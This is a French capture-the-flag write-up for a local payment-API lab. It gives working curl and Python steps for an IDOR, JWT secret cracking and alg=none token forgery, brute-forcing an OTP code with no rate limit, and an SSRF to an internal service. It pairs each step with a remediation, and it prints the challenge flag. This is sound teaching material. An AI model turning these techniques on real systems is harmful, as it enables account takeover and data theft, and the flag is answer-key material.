# Writeup — payflow-api (challenge5)

Difficulté : Moyen • Topics : IDOR → JWT → MFA bypass → SSRF
URL : http://localhost:8005 • Flag : `UNIALONE{jwt_mfa_id0r_ssrf_p4y_11c9}`

## Vue d'ensemble

Chaîne : **IDOR sur les comptes** (note de la direction → URL interne) →
**JWT** (secret faible crackable OU `alg=none`) pour élever le rôle →
**brute force du code OTP** (aucun rate limit) → **SSRF** via la console
webhook vers le service d'audit interne → flag.

---

## Étape 1 — Recon + connexion

```bash
curl -s http://localhost:8005/api/login -H 'Content-Type: application/json' \
  -d '{"u":"demo","p":"demo123"}'
# {"token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...."}
```

Décodage (sans vérifier) :

```bash
python3 - <<'EOF'
import base64, json
t = "<token>".split('.')
d = lambda s: json.loads(base64.urlsafe_b64decode(s + '=' * (-len(s) % 4)))
print(d(t[0])); print(d(t[1]))
# {"alg":"HS256","typ":"JWT"}
# {"sub":"demo","acc":"1001","role":"user","iat":...,"exp":...}
EOF
```

## Étape 2 — IDOR : lecture des comptes d'autrui

`/api/accounts/<id>` vérifie uniquement la **validité du token**, jamais que
`payload['acc'] == <id>` demandé :

```bash
curl -s http://localhost:8005/api/accounts/1000 -H "Authorization: Bearer $TOKEN"
```

```json
{"acc_id":"1000","owner":"admin","label":"Compte direction PayFlow",
 "balance":84200.0, "note":"Note direction : ... http://audit:9000/internal/report
 (service interne, sans authentification)."}
```

**Pourquoi ça marche** : autorisation au niveau objet absente.
**Remédiation** : comparer `row.owner == payload['sub']` (ou ACL), ids non
prévisibles en défense en profondeur.

## Étape 3 — JWT : élévation du rôle

Le token est signé HS256 avec un **secret de dev faible**. Crack avec la
wordlist fournie :

```bash
echo -n "$TOKEN" > tok.txt
john --format=HMAC-SHA256 --wordlist=<(curl -s http://localhost:8005/static/wordlist.txt) tok.txt
# flowmaster        (mode 16500 pour hashcat)
```

Forge d'un token admin (sub reste `demo` — le MFA est validé par compte) :

```bash
python3 - <<'EOF'
import jwt   # pip install PyJWT
print(jwt.encode({"sub":"demo","acc":"1001","role":"admin",
                  "iat":0,"exp":4102444800}, "flowmaster", algorithm="HS256"))
EOF
```

> **Chemin alternatif (alg=none)** : le serveur accepte les tokens non signés.
> ```bash
> python3 - <<'EOF'
> import base64, json
> b = lambda o: base64.urlsafe_b64encode(json.dumps(o).encode()).rstrip(b'=').decode()
> print(f"{b({'alg':'none','typ':'JWT'})}.{b({'sub':'demo','acc':'1001','role':'admin','exp':4102444800})}.")
> EOF
> ```
> Un token `role=admin` sans signature est accepté tel quel.

**Pourquoi ça marche** : secret faible + algorithme négocié côté serveur.
**Remédiation** : secret fort (256 bits), algorithme figé côté serveur
(rejeter `none`), vérification de `aud`/`iss`.

## Étape 4 — MFA bypass : brute force du code OTP (sans rate limit)

`/api/mfa/request` envoie un code à 4 chiffres ; `/api/mfa/verify` peut être
répété **sans limite**. On demande le code puis on brute 0000-9999 :

```bash
curl -s -X POST http://localhost:8005/api/mfa/request -H "Authorization: Bearer $ADMIN_TOKEN"
python3 - <<'EOF'
import urllib.request, json
TOK = "<ADMIN_TOKEN>"
for i in range(10000):
    code = f"{i:04d}"
    req = urllib.request.Request("http://localhost:8005/api/mfa/verify",
        data=json.dumps({"code": code}).encode(),
        headers={"Content-Type": "application/json", "Authorization": f"Bearer {TOK}"})
    try:
        if json.loads(urllib.request.urlopen(req).read()).get("verified"):
            print("[+] CODE:", code); break
    except Exception:
        pass
EOF
```

**Pourquoi ça marche** : pas de verrouillage après N échecs, pas d'expiration
agressive, code court. **Remédiation** : 3 échecs max puis invalidation,
 expiration 60 s, codes liés à la session, alertes.

## Étape 5 — SSRF : console webhook vers le service interne

MFA franchie pour `demo` + rôle `admin` forcé → la console webhook fetch
l'URL fournie depuis le réseau interne :

```bash
curl -s -X POST http://localhost:8005/api/webhooks/test \
  -H "Authorization: Bearer $ADMIN_TOKEN" -H 'Content-Type: application/json' \
  -d '{"url":"http://audit:9000/internal/report"}'
```

```json
{"status":"ok",
 "body":"{\n  \"service\": \"payflow-audit\",\n  \"classification\": \"INTERNE\",\n
  \"secret\": \"UNIALONE{jwt_mfa_id0r_ssrf_p4y_11c9}\", ...}"}
```

**Pourquoi ça marche** : la cible du fetch est entièrement contrôlée et le
service d'audit est sans authentification sur le réseau interne.
**Remédiation** : allow-list de cibles, blocage des plages privées, auth
mutuelle inter-services.

## Flag

```
UNIALONE{jwt_mfa_id0r_ssrf_p4y_11c9}
```

Emplacement : réponse de `http://audit:9000/internal/report` (conteneur
`audit`, réseau interne), également dans `flag.txt` à la racine du challenge.

## Récapitulatif remédiation

| Vuln | Cause racine | Fix |
|---|---|---|
| IDOR | pas d'autorisation objet | owner check / ACL |
| JWT | secret faible + alg négocié | secret fort, alg figé |
| MFA bypass | pas de rate limit, code court | 3 essais max, expiration |
| SSRF | fetch non restreint | allow-list + blocage IP privées |
